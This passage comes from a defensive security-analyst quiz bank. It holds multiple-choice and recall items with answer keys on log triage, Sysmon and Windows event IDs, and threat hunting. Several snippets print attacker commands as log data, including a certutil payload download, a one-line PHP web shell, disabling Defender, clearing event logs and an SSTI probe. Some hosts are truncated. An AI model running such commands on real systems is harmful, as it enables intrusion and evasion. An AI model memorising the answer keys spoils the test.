      type: "mc",
      prompt: "Review the outbound HTTP request log below from an internal web server (`10.10.4.25`). What vulnerability is being exploited?",
      snippet: `GET http://169.254.169 HTTP/1.1`,
      options: [
        "Server-Side Request Forgery (SSRF) targeting cloud instance metadata",
        "Cross-Site Request Forgery (CSRF)",
        "Stored Cross-Site Scripting (XSS)",
        "BGP Route Hijacking"
      ],
      answerIndex: 0,
      explanation: "Requests from a web server to link-local IP `169.254.169.254` indicate SSRF attempting to steal temporary cloud IAM credentials (mitigated by IMDSv2)."
    },
    {
      id: "cysa-66",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the email header snippet below from a phishing investigation. What email spoofing technique is evident?",
      snippet: `From: "CEO Executive Office" <ceo@company.com>\nReturn-Path: <bounce@mailer-promo-ru.example.net>\nAuthentication-Results: spf=fail; dkim=none; dmarc=fail`,
      options: [
        "Direct Display-Name and Envelope Sender Spoofing",
        "TLS Certificate Pinning Bypass",
        "DNS Sinkholing",
        "MAC Address Spoofing"
      ],
      answerIndex: 0,
      explanation: "The visible `From:` header spoofs `company.com`, while `Return-Path` and failed SPF/DKIM/DMARC checks expose an unauthorized external sender."
    },
    {
      id: "cysa-67",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "During a threat hunt across Linux web servers, an analyst finds a tiny PHP file (`status.php`) in `/var/www/html/uploads/` containing `<?php system($_GET['cmd']); ?>`. What is this artifact?",
      options: [
        "Web Shell",
        "Rootkit Kernel Module",
        "SQL Database Backup",
        "TLS Public Certificate"
      ],
      answerIndex: 0,
      explanation: "A web shell provides persistent remote command execution over HTTP/HTTPS via a script dropped inside a web-accessible directory."
    },
    {
      id: "cysa-68",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "An analyst detects `certutil.exe -urlcache -split -f http://198.51.100 C:\\ProgramData\\svchost.exe` in EDR process logs. What behavior does this represent?",
      options: [
        "Ingress Tool Transfer using a Living-off-the-Land Binary (LOLBin)",
        "Normal Windows Root Certificate Update",
        "Disk Defragmentation",
        "DHCP Lease Renewal"
      ],
      answerIndex: 0,
      explanation: "Attackers frequently abuse Windows `certutil.exe` to download secondary payloads from remote C2 servers."
    },
    {
      id: "cysa-69",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "Which MITRE ATT&CK tactic describes techniques attackers use to move from one compromised workstation to domain controllers or file servers across an internal network (such as PsExec, WMI, or RDP)?",
      options: [
        "Lateral Movement",
        "Reconnaissance",
        "Resource Development",
        "Initial Access"
      ],
      answerIndex: 0,
      explanation: "Lateral movement encompasses methods adversaries use to pivot across internal hosts in search of high-value assets."
    },
    {
      id: "cysa-70",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "Which vulnerability management concept explains why an organization should assess asset business criticality, network exposure, and compensating controls alongside CVSS scores?",
      options: [
        "Risk-Based Vulnerability Management (RBVM)",
        "Alphabetical Patching",
        "Security Through Obscurity",
        "Unauthenticated Banner Scanning"
      ],
      answerIndex: 0,
      explanation: "RBVM contextualizes technical CVSS scores with exploit intelligence (KEV/EPSS) and asset exposure to fix the highest real risks first."
    },
    {
      id: "cysa-71",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "A web application scanner flags that a session cookie lacks the `HttpOnly` flag. What specific attack does adding the `HttpOnly` flag mitigate?",
      options: [
        "Session cookie theft via Cross-Site Scripting (`document.cookie`)",
        "SQL Injection database enumeration",
        "UDP Reflection DDoS",
        "ARP Cache Poisoning"
      ],
      answerIndex: 0,
      explanation: "The `HttpOnly` flag blocks client-side JavaScript from reading the cookie via `document.cookie`, protecting sessions if XSS occurs."
    },
    {
      id: "cysa-72",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "A security audit finds that an internal API returns full stack traces, database table names, and framework version numbers when given malformed input. What weakness is this?",
      options: [
        "Improper Error Handling / Verbose Error Messages",
        "Race Condition (TOCTOU)",
        "Integer Overflow",
        "Clickjacking"
      ],
      answerIndex: 0,
      explanation: "Verbose error messages leak internal architecture details that help attackers craft targeted follow-on exploits."
    },
    {
      id: "cysa-73",
      domain: "Incident Response",
      type: "mc",
      prompt: "Which legal document should an incident response team issue immediately upon suspecting insider fraud or litigation to ensure IT does not purge emails, cloud logs, or endpoint images?",
      options: [
        "Legal Hold (Litigation Hold)",
        "Service Level Agreement (SLA)",
        "Memorandum of Understanding (MOU)",
        "Acceptable Use Policy (AUP)"
      ],
      answerIndex: 0,
      explanation: "A legal hold suspends routine data retention deletion schedules to preserve potential digital evidence."
    },
    {
      id: "cysa-74",
      domain: "Incident Response",
      type: "mc",
      prompt: "During memory forensics of a suspected Windows host using Volatility, which artifact can an analyst extract from RAM that is inaccessible on an encrypted hard drive once powered off?",
      options: [
        "Active network sockets, injected code, and BitLocker volume master keys",
        "BIOS manufacturing date only",
        "Physical monitor serial number only",
        "Unallocated tape backup labels"
      ],
      answerIndex: 0,
      explanation: "Volatile RAM holds running processes, unencrypted payloads, network connections, and active disk encryption keys."
    },
    {
      id: "cysa-75",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Which SIEM tuning technique suppresses known benign alerts—such as an authorized vulnerability scanner IP triggering port-scan rules during its scheduled Tuesday window—without disabling the rule globally?",
      options: [
        "Alert Suppression / Allowlist Exception Rule",
        "Disabling the SIEM Agent completely",
        "Deleting the Firewall Syslog Forwarder",
        "Lowering Password Complexity"
      ],
      answerIndex: 0,
      explanation: "Scoped suppression rules filter out expected scanner or admin activity while keeping detection active for unauthorized sources."
    },
    {
      id: "cysa-76",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Windows Security Event ID generated when special administrative privileges (such as `SeDebugPrivilege`) are assigned to a new logon session:",
      answers: ["4672"],
      explanation: "Event ID 4672 logs privileged logons (`Special privileges assigned to new logon`), helping track admin account usage."
    },
    {
      id: "cysa-77",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Sysmon Event ID generated when a process creates a file on disk (such as dropping a payload into `C:\\Users\\Public` or `Temp`):",
      answers: ["11"],
      explanation: "Sysmon Event ID 11 (`FileCreate`) records newly created files along with the process responsible."
    },
    {
      id: "cysa-78",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Sysmon Event ID generated when a process creates a thread inside another process (`CreateRemoteThread`, a primary indicator of process injection):",
      answers: ["8"],
      explanation: "Sysmon Event ID 8 (`CreateRemoteThread`) detects when one process injects and executes code inside a separate target process."
    },
    {
      id: "cysa-79",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the Windows command-line log snippet below. Which defense evasion technique is the attacker attempting?",
      snippet: `Set-MpPreference -DisableRealtimeMonitoring $true`,
      options: [
        "Impairing Defenses (Disabling Windows Defender Antivirus)",
        "Enabling BitLocker Drive Encryption",
        "Configuring Windows Firewall Logging",
        "Creating a Shadow Copy Snapshot"
      ],
      answerIndex: 0,
      explanation: "Modifying `Set-MpPreference` to disable real-time monitoring is a classic defense evasion technique before dropping payloads."
    },
    {
      id: "cysa-80",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the HTTP access log below. An automated tool sends thousands of requests per second for non-existent paths (`/admin_old.php`, `/backup2024.zip`, `/config.bak`) returning HTTP 404. What is occurring?",
      snippet: `198.51.100.55 - - [04/Dec/2026:19:10:04] "GET /backup2024.zip HTTP/1.1" 404 196`,
      options: [
        "Web Directory / Content Discovery Enumeration (e.g., Gobuster/Dirsearch)",
        "Stored Cross-Site Scripting (XSS)",
        "ARP Cache Poisoning",
        "BGP Route Hijacking"
      ],
      answerIndex: 0,
      explanation: "High-rate HTTP 404 bursts probing common administrative or backup filenames indicate automated directory brute-forcing."
    },
    {
      id: "cysa-81",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Which SIEM detection rule logic identifies a successful brute-force compromise rather than just failed login noise?",
      options: [
        "Multiple failed logon events (Event ID 4625) followed within a short window by a successful logon (Event ID 4624) for the same account",
        "A single failed logon event followed by a screen lock",
        "Normal morning logins between 8:00 AM and 9:00 AM from office IPs",
        "An expired TLS certificate on an internal intranet page"
      ],
      answerIndex: 0,
      explanation: "Correlating a burst of failures immediately followed by a success on the same account separates confirmed compromises from routine failed scans."
    },
    {
      id: "cysa-82",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "During a threat hunt, an analyst spots `rundll32.exe` making outbound HTTPS connections to an external IP address. Why is this a high-confidence anomaly?",
      options: [
        "System binaries like rundll32.exe, regsvr32.exe, and notepad.exe rarely initiate external internet connections directly",
        "rundll32.exe is exclusively used by web browsers for TLS handshakes",
        "Windows Update requires rundll32.exe to connect to port 443 every minute",
        "rundll32.exe only runs on Linux servers"
      ],
      answerIndex: 0,
      explanation: "Legitimate Windows utility binaries initiating external network connections strongly indicate process injection or proxy execution of malicious DLLs."
    },
    {
      id: "cysa-83",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "Which adversary technique involves hiding malicious code inside a legitimate Windows process (such as `explorer.exe` or `svchost.exe`) by unmapping its original code in memory and replacing it with a malicious executable?",
      options: [
        "Process Hollowing",
        "DNS Sinkholing",
        "VLAN Hopping",
        "MAC Flooding"
      ],
      answerIndex: 0,
      explanation: "Process hollowing spawns a legitimate process in a suspended state, carves out its executable memory, and writes malicious code inside."
    },
    {
      id: "cysa-84",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "Which threat intelligence methodology maps historical intrusions to specific threat actor groups (such as APT29 or FIN7) based on overlapping infrastructure, malware tooling, and victimology?",
      options: [
        "Threat Attribution / Diamond Model Analysis",
        "Stateless ACL Packet Filtering",
        "Disk Defragmentation",
        "RAID Parity Reconstruction"
      ],
      answerIndex: 0,
      explanation: "The Diamond Model correlates Adversary, Capability, Infrastructure, and Victim nodes to cluster campaigns and assess attribution."
    },
    {
      id: "cysa-85",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "Which vulnerability scanning issue occurs when a scanner fails to detect an actual critical vulnerability on a target host because the scan ran unauthenticated or lacked an updated plugin?",
      options: [
        "False Negative",
        "False Positive",
        "True Positive",
        "True Negative"
      ],
      answerIndex: 0,
      explanation: "A false negative misses a genuine vulnerability, leaving the organization unaware of real exposure."
    },
    {
      id: "cysa-86",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "Which cloud vulnerability finding occurs when an AWS EC2 instance metadata service still allows unauthenticated HTTP requests without session tokens (IMDSv1), making it vulnerable to SSRF credential theft?",
      options: [
        "IMDSv1 Enabled Instead of Enforcing IMDSv2",
        "S3 Bucket Object Lock Enabled",
        "CloudTrail Multi-Region Logging Enabled",
        "KMS Key Rotation Enabled"
      ],
      answerIndex: 0,
      explanation: "Enforcing IMDSv2 requires a session-oriented PUT request with a custom header, blocking simple GET-based SSRF metadata theft."
    },
    {
      id: "cysa-87",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "Which container security finding flags a Docker image built from an outdated `ubuntu:18.04` base image containing dozens of unpatched OpenSSL and glibc CVEs?",
      options: [
        "Vulnerable Base Image / Container Image Drift",
        "ARP Spoofing",
        "BGP Route Flap",
        "Split Tunneling"
      ],
      answerIndex: 0,
      explanation: "Container image scanning in CI/CD registries detects outdated base layers and vulnerable OS packages before deployment."
    },
    {
      id: "cysa-88",
      domain: "Incident Response",
      type: "mc",
      prompt: "During an incident investigation, why should an analyst mount a forensic disk image as read-only and work exclusively on a verified clone rather than the original seized drive?",
      options: [
        "To prevent altering file timestamps, metadata, or unallocated clusters and preserve evidentiary integrity",
        "To speed up wireless Wi-Fi throughput",
        "To automatically decrypt BitLocker without a recovery key",
        "To compress the drive into a smaller partition"
      ],
      answerIndex: 0,
      explanation: "Hardware write-blockers and read-only copies ensure original digital evidence remains completely unaltered for legal admissibility."
    },
    {
      id: "cysa-89",
      domain: "Incident Response",
      type: "mc",
      prompt: "An analyst finds a suspicious Windows binary and submits its SHA-256 hash—rather than uploading the file itself—to VirusTotal during an active breach investigation. Why is searching by hash preferred first?",
      options: [
        "Uploading the actual binary could tip off the attacker or leak confidential internal data embedded inside a custom payload",
        "SHA-256 hashes cannot be computed on Windows systems",
        "VirusTotal only accepts MD5 hashes",
        "Uploading binaries automatically formats the analyst's laptop"
      ],
      answerIndex: 0,
      explanation: "Threat actors monitor public sandboxes for newly uploaded custom payloads; querying the hash first checks reputation without exposing the file."
    },
    {
      id: "cysa-90",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Which security orchestration concept enriches a raw SIEM alert automatically—such as querying WHOIS, GeoIP, VirusTotal, and Active Directory user attributes—before an analyst opens the ticket?",
      options: [
        "SOAR Automated Alert Enrichment",
        "Manual Log Deletion",
        "Disk Partitioning",
        "DHCP Lease Exhaustion"
      ],
      answerIndex: 0,
      explanation: "SOAR enrichment playbooks gather threat intel and asset context automatically so Tier 1/2 analysts can triage alerts in seconds."
    },
    {
      id: "cysa-91",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Windows Security Event ID logged when an explicit credential logon occurs (`runas` or network authentication using alternate credentials):",
      answers: ["4648"],
      explanation: "Event ID 4648 (`A logon was attempted using explicit credentials`) frequently appears during lateral movement with stolen credentials."
    },
    {
      id: "cysa-92",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Sysmon Event ID generated when a process creates a named pipe (`PipeCreated`, commonly used by Cobalt Strike and PsExec for C2/IPC):",
      answers: ["17"],
      explanation: "Sysmon Event ID 17 logs named pipe creation, helping detect Cobalt Strike beacons and lateral movement tools."
    },
    {
      id: "cysa-93",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Sysmon Event ID generated when a WMI event filter or consumer is registered (`WmiEvent`, indicating fileless WMI persistence):",
      answers: ["19", "20", "21"],
      explanation: "Sysmon Event IDs 19, 20, and 21 track WMI filter, consumer, and binding registrations used for fileless persistence."
    },
     {
      id: "cysa-94",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the Windows command-line telemetry below. Which defense evasion technique is being executed?",
      snippet: `wevtutil.exe cl Security`,
      options: [
        "Clearing Windows Security Event Logs",
        "Enabling Sysmon Process Logging",
        "Exporting Active Directory Group Policy",
        "Configuring Windows Defender Exclusions"
      ],
      answerIndex: 0,
      explanation: "`wevtutil cl Security` clears the Windows Security event log and immediately generates Event ID 1102."
    },
    {
      id: "cysa-95",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the Linux `sudo` audit log snippet below. What privilege escalation attempt is shown?",
      snippet: `Dec 04 21:14:22 app02 sudo: pam_unix(sudo:auth): authentication failure; logname=www-data uid=33 tty=pts/0 user=www-data`,
      options: [
        "Compromised web server service account (`www-data`) attempting `sudo` privilege escalation",
        "Scheduled root backup job completing normally",
        "SSH key rotation for sysadmin",
        "NTP daemon clock adjustment"
      ],
      answerIndex: 0,
      explanation: "Non-interactive service accounts like `www-data` should never invoke `sudo`; this indicates an attacker got a web shell and tried escalating privileges."
    },
    {
      id: "cysa-96",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the DNS query pattern below observed in passive DNS logs. Why would a threat hunter flag `TXT` record responses exceeding 250 bytes sent to a single external domain?",
      snippet: `src=10.15.8.44 query=0x8f2a9c.data.tunnel-cdn.example.org type=TXT response_bytes=480`,
      options: [
        "Bi-directional DNS Tunneling (C2 commands returned inside large TXT records)",
        "Standard DHCP IP renewal",
        "Normal ARP address resolution",
        "Local printer discovery via Bonjour"
      ],
      answerIndex: 0,
      explanation: "Attackers use oversized DNS `TXT` or `NULL` responses to send encrypted C2 instructions back to an infected internal host."
    },
    {
      id: "cysa-97",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "During a threat hunt, an analyst compares all running Windows services and scheduled tasks across 500 identical corporate workstations and isolates binaries that appear on only 1 or 2 hosts. What hunting technique is this?",
      options: [
        "Least Frequency of Occurrence (Stacking / Long-Tail Analysis)",
        "Brute-Force Password Auditing",
        "Active Port Scanning",
        "BGP Route Tracing"
      ],
      answerIndex: 0,
      explanation: "Frequency stacking groups identical artifacts across an enterprise fleet so rare, anomalous persistence entries stand out immediately."
    },
    {
      id: "cysa-98",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "Which MITRE ATT&CK technique describes an adversary stealing a valid web session cookie or OAuth refresh token to bypass MFA completely without needing the victim's password?",
      options: [
        "Steal Web Session Cookie / Adversary-in-the-Middle Token Theft",
        "ARP Spoofing",
        "MAC Flooding",
        "SYN Flood"
      ],
      answerIndex: 0,
      explanation: "Replaying stolen session tokens bypasses MFA authentication prompts; Conditional Access token binding and short session lifetimes help counter it."
    },
    {
      id: "cysa-99",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "Which Windows forensic artifact records evidence of executed programs—including execution count, last run timestamp, and loaded DLLs—in `C:\\Windows\\Prefetch\\*.pf`?",
      options: [
        "Windows Prefetch Files",
        "Browser Favicon Cache",
        "Hosts File",
        "Print Spooler Queue"
      ],
      answerIndex: 0,
      explanation: "Prefetch files prove that a specific executable ran on a Windows workstation, even if the attacker later deleted the binary."
    },
    {
      id: "cysa-100",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "Which vulnerability scoring metric group adjusts a CVE's severity based on organization-specific factors such as whether the affected server is isolated behind a WAF or stores regulated PII?",
      options: [
        "CVSS Environmental Metric Group",
        "CVSS Base Metric Group",
        "CVSS Temporal Metric Group",
        "EPSS Percentile Rank"
      ],
      answerIndex: 0,
      explanation: "CVSS Environmental metrics tailor severity scores using Confidentiality/Integrity/Availability requirements and modified attack vectors."
    },
    {
      id: "cysa-101",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "Which CVSS metric group accounts for factors that change over time across the industry, such as whether functional exploit code has been published or an official vendor patch is available?",
      options: [
        "CVSS Temporal Metric Group",
        "CVSS Base Metric Group",
        "CVSS Environmental Metric Group",
        "CIA Triad Baseline"
      ],
      answerIndex: 0,
      explanation: "Temporal metrics track Exploit Code Maturity, Remediation Level, and Report Confidence as conditions evolve after disclosure."
    },
    {
      id: "cysa-102",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "An authenticated vulnerability scan reveals that an internal web server still supports TLS 1.0 and TLS 1.1 alongside weak RC4 cipher suites. What is the proper remediation?",
      options: [
        "Disable TLS 1.0/1.1 and weak ciphers on the web server, enforcing TLS 1.2 and TLS 1.3 with AEAD cipher suites",
        "Switch the website from HTTPS port 443 to HTTP port 80",
        "Enable self-signed SSLv3 certificates",
        "Disable HSTS headers"
      ],
      answerIndex: 0,
      explanation: "Deprecating legacy TLS versions and weak ciphers eliminates protocol downgrade and cryptographic weakness findings."
    },
    {
      id: "cysa-103",
      domain: "Incident Response",
      type: "mc",
      prompt: "During an incident involving a compromised cloud IAM access key (`AKIA...`), what is the immediate containment action an analyst should execute?",
      options: [
        "Revoke/deactivate the compromised IAM key immediately and audit CloudTrail logs for unauthorized API calls",
        "Wait 30 days for scheduled key rotation",
        "Delete the AWS CloudTrail logs",
        "Share the key in a public GitHub issue to test if it still works"
      ],
      answerIndex: 0,
      explanation: "Deactivating leaked cloud API keys immediately stops unauthorized resource creation, privilege escalation, or S3 data exfiltration."
    },
    {
      id: "cysa-104",
      domain: "Incident Response",
      type: "mc",
      prompt: "Which phase of the PICERL incident response lifecycle focuses on validating patched systems, restoring clean backups, and monitoring closely for signs of attacker re-entry?",
      options: [
        "Recovery",
        "Preparation",
        "Identification",
        "Containment"
      ],
      answerIndex: 0,
      explanation: "Recovery returns hardened, verified systems back to production operations with heightened monitoring."
    },
    {
      id: "cysa-105",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Which network monitoring architecture uses a passive hardware optical or electrical splitter on a trunk link so a sensor receives an exact copy of every packet without dropping frames under heavy load?",
      options: [
        "Network TAP (Test Access Point)",
        "DHCP Relay Agent",
        "NAT Gateway",
        "Split-Tunnel VPN"
      ],
      answerIndex: 0,
      explanation: "A hardware TAP guarantees lossless full-duplex packet capture, whereas switch SPAN ports can drop packets during congestion."
    },
    {
      id: "cysa-106",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Sysmon Event ID generated when a process image/executable is created (`ProcessCreate`, capturing full command-line arguments and parent process):",
      answers: ["1"],
      explanation: "Sysmon Event ID 1 logs every new process creation with hashes, command-line arguments, and parent process lineage."
    },
    {
      id: "cysa-107",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Sysmon Event ID generated when a DLL or executable module is loaded by a running process (`ImageLoaded`, useful for spotting DLL side-loading):",
      answers: ["7"],
      explanation: "Sysmon Event ID 7 (`ImageLoaded`) records DLLs loaded into processes along with signature verification status."
    },
    {
      id: "cysa-108",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Windows Security Event ID generated when a user attempts to change or reset a password on an account:",
      answers: ["4723", "4724"],
      explanation: "Event ID 4723 logs a user attempting to change their own password, while Event ID 4724 logs an administrator resetting another user's password."
    },
    {
      id: "cysa-109",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the Windows command-line log snippet below. Which discovery technique is the attacker executing?",
      snippet: `nltest.exe /domain_trusts /all_trusts`,
      options: [
        "Active Directory Domain & Forest Trust Enumeration",
        "Deleting Volume Shadow Copies",
        "Clearing Windows Event Logs",
        "Disabling Windows Defender Firewall"
      ],
      answerIndex: 0,
      explanation: "`nltest /domain_trusts` queries trusted Active Directory domains so attackers can map lateral movement paths across forests."
    },
    {
      id: "cysa-110",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the Zeek (Bro) `conn.log` observation below: an internal host makes 1,400 outbound TCP connections to different external IPs on port 445 (`SMB`) within 10 seconds. What is occurring?",
      snippet: `orig_h=10.12.4.88 resp_p=445 proto=tcp conn_state=S0 count=1400`,
      options: [
        "Outbound SMB Worm / Port Scan Propagation (Blocked by Perimeter Firewall)",
        "Normal Windows Time Synchronization",
        "DNS Zone Transfer",
        "Authorized Cloud Backup"
      ],
      answerIndex: 0,
      explanation: "Connection state `S0` (SYN sent, no reply) across thousands of external IPs on port 445 shows an infected host scanning outward for SMB targets."
    },
    {
      id: "cysa-111",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the HTTP request snippet below from an application log. Which server-side vulnerability is being exploited?",
      snippet: `GET /api/render?template={{7*7}} HTTP/1.1 -> Response: "49"`,
      options: [
        "Server-Side Template Injection (SSTI)",
        "Cross-Site Request Forgery (CSRF)",
        "Clickjacking",
        "ARP Spoofing"
      ],
      answerIndex: 0,
      explanation: "When template expressions like `{{7*7}}` evaluate mathematically on the server (`49`), SSTI is present and can often escalate to Remote Code Execution."
    },
    {
      id: "cysa-112",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "During a threat hunt, an analyst searches Windows endpoints for newly created executable files inside `C:\\Users\\Public\\`, `C:\\ProgramData\\`, and `%APPDATA%\\Local\\Temp\\`. Why do hunters focus heavily on these folders?",
      options: [
        "Standard user accounts have write permissions to these directories without needing local admin UAC elevation",
        "Windows kernel drivers are stored exclusively in `C:\\Users\\Public`",
        "EDR agents are prohibited from scanning `%APPDATA%`",
        "Only digitally signed Microsoft binaries can run from `Temp`"
      ],
      answerIndex: 0,
      explanation: "World-writable staging directories allow initial-access payloads to drop and execute under standard user privileges."
    },
    {
      id: "cysa-113",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "Which MITRE ATT&CK technique involves an adversary abusing a signed, vulnerable third-party kernel driver (BYOVD) to disable EDR processes from kernel mode?",
      options: [
        "Bring Your Own Vulnerable Driver (BYOVD / Exploitation for Privilege Escalation)",
        "DNS Cache Poisoning",
        "Typosquatting",
        "Smurf Flood"
      ],
      answerIndex: 0,
      explanation: "BYOVD loads a legitimate, validly signed driver containing a known privilege-escalation bug to gain kernel-level access and blind security tools."
    },
    {
      id: "cysa-114",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "Which Windows forensic artifact tracks USB thumb drives and external storage devices ever connected to a workstation, including serial numbers and first/last connection timestamps?",
      options: [
        "SYSTEM Registry Hive (`USBSTOR` key) & `setupapi.dev.log`",
        "Browser Autofill History",
        "DNS Resolver Cache",
        "Print Spooler Shadow Files"
      ],
      answerIndex: 0,
      explanation: "Inspecting `HKLM\\SYSTEM\\CurrentControlSet\\Enum\\USBSTOR` and `setupapi.dev.log` establishes removable media history during data theft investigations."
    },
    {
      id: "cysa-115",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "Which vulnerability management concept uses machine-readable Security Content Automation Protocol (SCAP) identifiers like `cpe:2.3:o:microsoft:windows_11:...` to standardize product and OS naming?",
      options: [
        "CPE (Common Platform Enumeration)",
        "CWE (Common Weakness Enumeration)",
        "STIX (Structured Threat Information Expression)",
        "SAML"
      ],
      answerIndex: 0,
      explanation: "CPE provides standardized naming syntax for operating systems, applications, and hardware devices so scanners can match inventory to CVEs."
    },
    {
      id: "cysa-116",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "A web application security assessment reveals that a JWT (JSON Web Token) accepts alg none without verifying a cryptographic signature. What is the direct security impact?",
      options: [
        "Authentication Bypass / Privilege Escalation (attackers can forge arbitrary claims like `role: admin`)",
        "Denial of Service via UDP amplification",
        "Physical BIOS password reset",
        "ARP table exhaustion"
      ],
      answerIndex: 0,
      explanation: "Accepting unsigned `alg: none` tokens allows attackers to modify payload claims and impersonate any user."
    },
    {
      id: "cysa-117",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "Which API security vulnerability occurs when an endpoint exposes excessive internal object fields (such as `is_admin`, `password_hash`, or `ssn`) in its JSON response while relying on the frontend UI to hide them?",
      options: [
        "Broken Object Property Level Authorization (Excessive Data Exposure)",
        "SYN Flood",
        "VLAN Hopping",
        "DNS Sinkholing"
      ],
      answerIndex: 0,
      explanation: "APIs must filter sensitive properties on the server side rather than returning full database records to the client."
    },
    {
      id: "cysa-118",
      domain: "Incident Response",
      type: "mc",
      prompt: "During an incident investigation, an analyst calculates both MD5 and SHA-256 hashes of a collected forensic evidence file. Why is SHA-256 required alongside legacy MD5?",
      options: [
        "MD5 is vulnerable to cryptographic hash collisions, whereas SHA-256 provides collision-resistant integrity verification",
        "SHA-256 compresses the disk image by 90%",
        "MD5 cannot be run on files larger than 10 MB",
        "SHA-256 automatically decrypts ransomware files"
      ],
      answerIndex: 0,
      explanation: "MD5 is kept only for legacy tool compatibility; SHA-256 guarantees collision-resistant proof of evidence integrity."
    },
    {
      id: "cysa-119",
      domain: "Incident Response",
      type: "mc",
      prompt: "When containing an active Business Email Compromise (BEC) incident in Microsoft 365, which persistence mechanism must analysts check immediately after resetting the victim's password and revoking sessions?",
      options: [
        "Malicious Inbox Forwarding Rules and Unauthorized OAuth App Consents",
        "Local Printer Driver Versions",
        "Desktop Wallpaper Settings",
        "Monitor Refresh Rate"
      ],
      answerIndex: 0,
      explanation: "Attackers routinely create hidden inbox rules to auto-forward financial emails externally and register rogue OAuth apps to retain access after password resets."
    },
    {
      id: "cysa-120",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Which security operation converts raw threat intelligence reports into actionable SIEM correlation rules, EDR behavioral queries, and firewall blocklists?",
      options: [
        "Threat Intelligence Operationalization",
        "Disk Defragmentation",
        "Capacity Load Balancing",
        "Hardware Asset Disposal"
      ],
      answerIndex: 0,
      explanation: "Operationalizing threat intel translates TTPs and IOCs from reports into concrete detection analytics and preventive blocks."
    },
    {
      id: "cysa-121",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Windows Security Event ID generated when an existing user account is enabled (`A user account was enabled`):",
      answers: ["4722"],
      explanation: "Event ID 4722 logs when a disabled account (such as a dormant service or former employee account) is re-enabled."
    },
    {
      id: "cysa-122",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Sysmon Event ID generated when a process creates a remote/network file share or when a driver is loaded (`DriverLoad`, useful for detecting BYOVD rootkits):",
      answers: ["6"],
      explanation: "Sysmon Event ID 6 (`DriverLoad`) logs kernel driver loads along with their cryptographic hashes and signature status."
    },
    {
      id: "cysa-123",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Windows Security Event ID logged when Kerberos service ticket operations occur (`A Kerberos service ticket was requested`, used to detect Kerberoasting):",
      answers: ["4769"],
      explanation: "Event ID 4769 logs TGS requests; filtering for RC4 encryption (`0x17`) on service accounts helps detect Kerberoasting."
    },
     {
      id: "cysa-124",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the Windows command-line log snippet below. Which credential access or discovery technique is being executed?",
      snippet: `net group "Domain Admins" /domain`,
      options: [
        "Enumerating Privileged Active Directory Domain Administrator Accounts",
        "Disabling Windows Defender Firewall",
        "Clearing Windows Security Audit Logs",
        "Creating a Volume Shadow Copy"
      ],
      answerIndex: 0,
      explanation: "Querying `net group 'Domain Admins' /domain` is a classic discovery step attackers run after initial foothold to identify high-value targets."
    },
    {
      id: "cysa-125",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the firewall telemetry below: an internal workstation (`10.40.12.19`) attempts outbound connections to TCP port 25 (`SMTP`) across 300 external mail servers in 5 seconds. What is the most likely cause?",
      snippet: `src=10.40.12.19 dport=25 proto=tcp action=DENY count=300`,
      options: [
        "Endpoint infected with a spam-bot or mass-mailer malware blocked by egress port 25 filtering",
        "Normal Microsoft Outlook calendar sync",
        "Authorized DNS zone transfer",
        "Windows Update peer-to-peer delivery"
      ],
      answerIndex: 0,
      explanation: "Workstations should never send direct outbound SMTP traffic to external servers; egress filtering blocks spam-bot C2 and abuse."
    },
    {
      id: "cysa-126",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the HTTP request snippet below from a web server access log. Which web vulnerability is being tested?",
      snippet: `GET /redirect?url=https://example.com HTTP/1.1 -> 302 Found`,
      options: [
        "Open Redirect",
        "SQL Injection",
        "Buffer Overflow",
        "ARP Cache Poisoning"
